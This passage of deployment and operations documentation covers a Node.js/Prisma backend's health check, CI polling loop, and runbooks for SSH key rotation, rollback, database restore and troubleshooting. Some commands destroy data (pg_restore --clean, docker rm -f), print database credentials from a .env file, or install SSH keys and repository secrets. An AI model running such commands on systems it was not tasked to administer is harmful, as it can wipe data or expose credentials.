The underlying health check in [`backend/src/shared/database/prisma.ts`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/src/shared/database/prisma.ts#L61-L69) sends an atomic query directly to the database:
```typescript
// Source: backend/src/shared/database/prisma.ts lines 61-69
public async healthCheck(): Promise<boolean> {
  try {
    await this.client.$queryRaw`SELECT 1`;
    return true;
  } catch (error) {
    logger.error({ error }, 'Prisma database healthcheck failed');
    return false;
  }
}
```

---

### 4.2 Complete Response Payloads

#### HTTP 200 OK — Healthy System (`UP`)
Returned when the Node.js process is active, database connections are established, and query execution succeeds:
```json
{
  "status": "UP",
  "timestamp": "2026-10-29T00:15:12.451Z",
  "services": {
    "database": "CONNECTED"
  },
  "environment": "development",
  "uptimeSeconds": 142
}
```

#### HTTP 503 Service Unavailable — Unhealthy System (`DOWN`)
Returned when the database container is unready, overloaded, or unreachable:
```json
{
  "status": "DOWN",
  "timestamp": "2026-10-29T00:15:14.102Z",
  "services": {
    "database": "DISCONNECTED"
  },
  "environment": "development",
  "uptimeSeconds": 3
}
```

---

### 4.3 Polling Loop Dynamics
Immediately following `sudo systemctl restart "$service_name"`, the remote deployment script executes a 6-attempt polling loop with a 5-second backoff interval (providing a 30-second window for complete application boot):

```bash
# Source: .github/workflows/deploy.yml lines 338-348
for attempt in 1 2 3 4 5 6; do
  if curl --fail --silent --show-error "$healthcheck_url"; then
    echo "Health check passed on attempt $attempt"
    exit 0
  fi
  echo "Health check retry $attempt/6..."
  sleep 5
done

echo "Health check failed after 6 attempts"
exit 1
```

If the health check does not return HTTP 200 within 6 attempts, the script exits with status `1`. The `trap report_failure ERR` trap fires, dumping the output of `sudo systemctl status "$service_name" --no-pager` to the GitHub Actions log console, and marks the deployment as failed.

---

### 4.4 Loopback HTTP Constraint Rationale
The deployment workflow strictly enforces that `HEALTHCHECK_URL` must match:
```bash
healthcheck_pattern='^http://127\.0\.0\.1:[0-9]+/[a-zA-Z0-9._/?=&-]*$'
```
*Why this constraint is mandatory:*
1. **Zero External Exposure:** The health check probe executes strictly within the host machine over the internal loopback interface (`127.0.0.1`). It never traverses the public internet or external DNS resolvers.
2. **DNS & Ingress Independence:** Deployments succeed or fail based solely on the health of the local Node.js application and its Dockerized database, unaffected by third-party CDN issues, DNS TTL propagation delays, or AWS security group edge misconfigurations.
3. **Protection Against SSRF & Hijacking:** By prohibiting domain names and external IP addresses, no attacker can redirect the deployment verification probe to a rogue external server.

---

## 5. Operational Runbooks (Full Copy-Pasteable Commands)

### 5.1 Runbook 1: Manual Deployment Trigger & Workflow Re-Run (gh CLI)

When an emergency hotfix is approved or an intermittent network timeout occurs, operators can manage deployments directly via the GitHub CLI (`gh`):

```bash
# 1. Authenticate with GitHub CLI
gh auth status

# 2. Trigger the deploy workflow manually on the develop branch
gh workflow run deploy.yml --ref develop

# 3. View active running workflow status
gh run list --workflow=deploy.yml --limit 5

# 4. Watch the live console output of the latest run
gh run watch $(gh run list --workflow=deploy.yml --limit 1 --json databaseId --jq '.[0].databaseId')

# 5. Re-run failed jobs from a specific run ID without rebuilding passed steps
gh run rerun <RUN_ID> --failed
```

---

### 5.2 Runbook 2: Rotating EC2 SSH Keys & Known Hosts (Ed25519)

To maintain enterprise security standards, deployment SSH keypairs must be rotated every 90 days or immediately if a developer workstation is compromised:

```bash
# ==============================================================================
# Step A: Generate New Cryptographic Ed25519 Keypair (On Administrator Machine)
# ==============================================================================
ssh-keygen -t ed25519 -C "github-actions-deploy-$(date +%Y%m%d)" -f ./deploy_ed25519 -N ""

# ==============================================================================
# Step B: Install Public Key on EC2 Host
# ==============================================================================
# Append deploy_ed25519.pub to /home/ubuntu/.ssh/authorized_keys on the EC2 host:
cat ./deploy_ed25519.pub | ssh ubuntu@<EC2_HOST_IP> "mkdir -p ~/.ssh && chmod 700 ~/.ssh && cat >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys"

# ==============================================================================
# Step C: Capture Current Host Key Signature
# ==============================================================================
ssh-keyscan -H <EC2_HOST_IP> > ./new_known_hosts

# ==============================================================================
# Step D: Update GitHub Repository Secrets via GitHub CLI
# ==============================================================================
gh secret set EC2_SSH_KEY < ./deploy_ed25519
gh secret set EC2_KNOWN_HOSTS < ./new_known_hosts
gh secret set EC2_HOST --body "<EC2_HOST_IP>"

# ==============================================================================
# Step E: Clean Up Local Private Key Copies Securely
# ==============================================================================
shred -u ./deploy_ed25519
rm -f ./deploy_ed25519.pub ./new_known_hosts
```

---

### 5.3 Runbook 3: Zero-Downtime Verification & Structured Pino Live Log Streaming

When verifying a deployment directly on the EC2 host, use these non-destructive monitoring commands:

```bash
# 1. Check systemd daemon status and active uptime
sudo systemctl status codecrew.service --no-pager

# 2. Follow live structured Pino application logs
journalctl -u codecrew.service -f -n 100 --no-pager

# 3. Stream and format Pino logs using pino-pretty (if installed globally)
journalctl -u codecrew.service -f -n 100 --no-pager | npx pino-pretty

# 4. Verify Docker container status for PostgreSQL 18
sudo docker compose -f /home/ubuntu/codecrew/docker-compose.yml ps

# 5. Check PostgreSQL database liveness directly inside the container
sudo docker exec -it $(sudo docker ps -qf "name=postgres") pg_isready -U hired -d hired

# 6. Execute an immediate loopback health probe query
curl -s -i http://127.0.0.1:3000/health | jq .

# 7. Monitor live loopback queries in a 1-second refresh loop
watch -n 1 'curl -s http://127.0.0.1:3000/health | jq "{status, uptime: .uptimeSeconds, db: .services.database}"'
```

---

### 5.4 Runbook 4: Emergency Handbrake Rollback Procedure

When an unexpected regression or production incident occurs post-deployment, follow this structured decision tree:

```mermaid
flowchart TD
    Incident["Incident Declared:<br/>Production Defect / Healthcheck Failure"] --> TypeCheck{"Determine Failure Domain"}
    
    TypeCheck -->|"Code Defect Only<br/>(No Database Schema Changes)"| CodeRevert["Fast Git Revert<br/>1. git revert HEAD -m 1<br/>2. git push origin develop<br/>3. CI redeploys previous commit"]
    
    TypeCheck -->|"Database Migration Failure<br/>(Schema Drift or Failed Migration)"| DBRevert{"Did Migration Corrupt Data?"}
    
    DBRevert -->|"No Data Loss<br/>(Fix with Forward Migration)"| ForwardMigrate["Author Forward Migration<br/>1. Create additive schema patch<br/>2. Test locally in Docker<br/>3. Push PR to develop"]
    
    DBRevert -->|"Data Corrupted / Unrecoverable"| RestoreSnapshot["Disaster Recovery<br/>1. Stop systemd service<br/>2. Restore PostgreSQL dump<br/>3. Re-align Prisma migration lock<br/>4. Restart service"]
    
    CodeRevert --> VerifyRecovery["Verify http://127.0.0.1:3000/health == 200 UP"]
    ForwardMigrate --> VerifyRecovery
    RestoreSnapshot --> VerifyRecovery
```

#### Step-by-Step Emergency Shell Commands

#### Scenario A: Immediate Code Rollback (No Schema Changes)
```bash
# 1. Identify the last known good commit SHA
git log --oneline -n 5

# 2. Create a clean revert commit
git revert HEAD --no-edit

# 3. Push immediately to trigger automated redeployment
git push origin develop
```

#### Scenario B: Manual Emergency Host Fallback (Direct EC2 Intervention)
If GitHub Actions is unavailable or offline, an operator with emergency SSH access can roll back the application manually:
```bash
# 1. SSH into the host
ssh ubuntu@<EC2_HOST_IP>

# 2. Navigate to application deployment directory
cd /home/ubuntu/codecrew/backend

# 3. Check out the previous release tag or stable commit
git checkout <STABLE_COMMIT_SHA>

# 4. Rebuild the application binary
export NODE_OPTIONS="--max-old-space-size=512"
npm run prisma:generate
npm run build

# 5. Restart the systemd service
sudo systemctl restart codecrew

# 6. Verify health
curl -s http://127.0.0.1:3000/health | jq .
```

---

### 5.5 Runbook 5: Disaster Recovery & Database Snapshot Restore

In the event of accidental data corruption or volume failure, use this procedure to restore PostgreSQL data from a backup snapshot:

```bash
# ==============================================================================
# Step 1: Create an Ad-Hoc Snapshot Before Disaster Recovery
# ==============================================================================
sudo docker exec -t $(sudo docker ps -qf "name=postgres") \
  pg_dump -U hired -d hired -Fc > "/home/ubuntu/backups/pre_restore_$(date +%Y%m%d_%H%M%S).dump"

# ==============================================================================
# Step 2: Stop the Application Service to Terminate Incoming Traffic
# ==============================================================================
sudo systemctl stop codecrew.service

# ==============================================================================
# Step 3: Restore the Target Database Dump File
# ==============================================================================
TARGET_BACKUP="/home/ubuntu/backups/hired_backup_20261028_000000.dump"

sudo docker exec -i $(sudo docker ps -qf "name=postgres") \
  pg_restore -U hired -d hired --clean --if-exists < "$TARGET_BACKUP"

# ==============================================================================
# Step 4: Verify and Catch Up Prisma Migrations
# ==============================================================================
cd /home/ubuntu/codecrew/backend
npx prisma migrate status
npx prisma migrate deploy

# ==============================================================================
# Step 5: Restart the Application and Confirm Health
# ==============================================================================
sudo systemctl start codecrew.service
sleep 5
curl -s http://127.0.0.1:3000/health | jq .
```

---

## 6. Troubleshooting Field Guide (Exact Errors, Root Causes & Fixes)

### Issue 1: SSH Host Key Verification Failure
- **Exact Terminal Error:**
  ```text
  Host key verification failed.
  rsync: connection unexpectedly closed (0 bytes received so far) [sender]
  rsync error: error in rsync protocol data stream (code 12) at io.c(231) [sender=3.2.7]
  ```
- **Root Cause:** The EC2 host was reprovisioned with a new IP address, the underlying network interface changed, or the `EC2_KNOWN_HOSTS` repository secret contains an outdated public key fingerprint.
- **Resolution Steps:**
  ```bash
  # Step 1: Scan the fresh host key fingerprint
  ssh-keyscan -H <EC2_HOST_IP> > /tmp/new_known_hosts

  # Step 2: Verify the output is non-empty
  test -s /tmp/new_known_hosts

  # Step 3: Update the GitHub secret
  gh secret set EC2_KNOWN_HOSTS < /tmp/new_known_hosts

  # Step 4: Re-run the deployment workflow
  gh run rerun <FAILED_RUN_ID> --failed
  ```

---

### Issue 2: Node.js Memory Exhaustion / OOM Killer
- **Exact Terminal Error:**
  ```text
  <--- Last few GCs --->
  [28491:0x56087b0]    45210 ms: Mark-sweep (reduce) 498.4 (514.2) -> 497.1 (514.2) MB
  <--- JS stacktrace --->
  FATAL ERROR: Ineffective mark-compacts near heap limit Allocation failed - JavaScript heap out of memory
  Deployment failed with exit code 137
  ```
- **Root Cause:** Building TypeScript via `tsc` or generating the Prisma client on memory-constrained AWS instances (e.g., `t3.small` with 2 GB RAM) exceeds physical memory, triggering the Linux kernel Out-Of-Memory (OOM) killer (signal 9 / exit code 137).
- **Resolution Steps:**
  ```bash
  # Step 1: Check existing swap space
  free -h

  # Step 2: If swap is 0 or less than 2GB, create a permanent 2GB swapfile
  sudo fallocate -l 2G /swapfile
  sudo chmod 600 /swapfile
  sudo mkswap /swapfile
  sudo swapon /swapfile
  echo '/swapfile none swap sw 0 0' | sudo tee -a /etc/fstab

  # Step 3: Ensure NODE_OPTIONS limits memory in ~/.bashrc or systemd unit
  echo 'export NODE_OPTIONS="--max-old-space-size=512"' >> /home/ubuntu/.bashrc

  # Step 4: Restart the build
  sudo systemctl restart codecrew
  ```

---

### Issue 3: Docker Port Collisions on EC2 Host
- **Exact Terminal Error:**
  ```text
  Error response from daemon: driver failed programming external connectivity on endpoint codecrew-postgres-1:
  Bind for 127.0.0.1:5433 failed: port is already allocated
  ```
- **Root Cause:** An orphaned PostgreSQL container or a lingering local PostgreSQL instance installed directly on the host OS is already listening on loopback port `5433`.
- **Resolution Steps:**
  ```bash
  # Step 1: Identify the process holding port 5433
  sudo ss -tulpn | grep 5433

  # Step 2: If a conflicting Docker container is running, remove it
  sudo docker ps -a | grep 5433
  sudo docker rm -f $(sudo docker ps -qf "publish=5433")

  # Step 3: If a native system process is listening, stop it
  sudo systemctl stop postgresql 2>/dev/null || true

  # Step 4: Restart Docker Compose
  cd /home/ubuntu/codecrew
  sudo docker compose --env-file .env up -d --wait --wait-timeout 60
  ```

---

### Issue 4: Prisma Migration Drift / Lockout
- **Exact Terminal Error:**
  ```text
  Error: P3005
  The database schema is not empty. Read more about how to baseline an existing production database:
  https://pris.ly/d/migrate-baseline
  -- OR --
  Migration `20261023150000_add_order_status` was modified after it was applied.
  ```
- **Root Cause:** A developer manually edited a previously committed SQL migration file, or a manual `ALTER TABLE` query was run on the production database, causing the checksum in the `_prisma_migrations` table to drift.
- **Resolution Steps:**
  ```bash
  cd /home/ubuntu/codecrew/backend

  # Step 1: Inspect the migration status and identify drifted migrations
  npx prisma migrate status

  # Step 2: If the migration was already applied safely, mark it resolved
  npx prisma migrate resolve --applied "20261023150000_add_order_status"

  # Step 3: If a failed migration must be re-run, mark it rolled back
  # npx prisma migrate resolve --rolled-back "20261023150000_add_order_status"

  # Step 4: Re-apply pending migrations
  npx prisma migrate deploy
  ```

---

### Issue 5: Healthcheck Loopback Timeout / HTTP 503
- **Exact Terminal Error:**
  ```text
  Health check retry 6/6...
  curl: (22) The requested URL returned error: 503 Service Unavailable
  Health check failed after 6 attempts
  Deployment failed with exit code 1
  ```
- **Root Cause:** The Node.js application booted, but the database connection failed (e.g., incorrect `DATABASE_URL` credentials in `backend/.env`, or the PostgreSQL container took longer than 60 seconds to complete internal recovery).
- **Resolution Steps:**
  ```bash
  # Step 1: Dump the last 50 lines of systemd application logs
  sudo journalctl -u codecrew.service -n 50 --no-pager

  # Step 2: Check database container connectivity from host
  curl -v http://127.0.0.1:3000/health

  # Step 3: Verify the database credentials in backend/.env
  cat /home/ubuntu/codecrew/backend/.env | grep DATABASE_URL

  # Step 4: Test direct connection to the database
  sudo docker exec -it $(sudo docker ps -qf "name=postgres") pg_isready -U hired -d hired

  # Step 5: Manually trigger the health endpoint once the database is online
  curl -s http://127.0.0.1:3000/health | jq .
  ```

---

## 7. Security Invariants & Compliance Checklist

The HireD delivery pipeline enforces continuous compliance across the following non-negotiable security requirements:

| Security Invariant | Pipeline Enforcement Point | Verification Standard |
| :--- | :--- | :--- |
| **Principle of Least Privilege** | Workflow Permissions Block (`deploy.yml` lines 9–11) | GitHub Actions token is restricted to `contents: read` and `pull-requests: read`. Token cannot modify code or release artifacts. |
| **Ephemeral Key Security** | Deployment Job Steps (`deploy.yml` lines 244–249, 351–362) | SSH keys are created exclusively in `$RUNNER_TEMP` with `chmod 600`. Keys are wiped with `shred -u` in an unconditional `always()` block. |
| **Input Parameter Sanitization** | Configuration Validation (`deploy.yml` lines 226–234) | Strict POSIX regex guards validate `HOST`, `DEPLOY_USER`, `DEPLOY_PATH`, and `SERVICE_NAME` to prevent shell injection. |
| **Loopback Network Isolation** | Healthcheck URL Validation (`deploy.yml` lines 230–234) | Healthcheck probe is strictly bound to `http://127.0.0.1:[port]/...`. Public IPs and external domain names are prohibited. |
| **Zero-Secret Persistence** | File Synchronization (`deploy.yml` lines 272–273) | `rsync` explicitly excludes `.env` and `*/.env`. Server secrets are maintained out-of-band and never committed to version control. |
| **Migration Integrity Assurance** | Migration Guard (`deploy.yml` lines 258–265) | Pre-deployment check asserts that `backend/prisma/migrations` is populated. Synchronizing an empty directory triggers an immediate abort. |
| **Fail-Closed Execution** | Remote Bash Script (`deploy.yml` lines 293, 301–305) | `set -Eeuo pipefail` ensures any unhandled error or missing variable terminates execution instantly and dumps daemon logs. |
| **Immutable Database Audit** | Prisma Migration History (`_prisma_migrations`) | All schema updates use `prisma migrate deploy`. Destructive operations like `prisma db push` are strictly barred in production. |
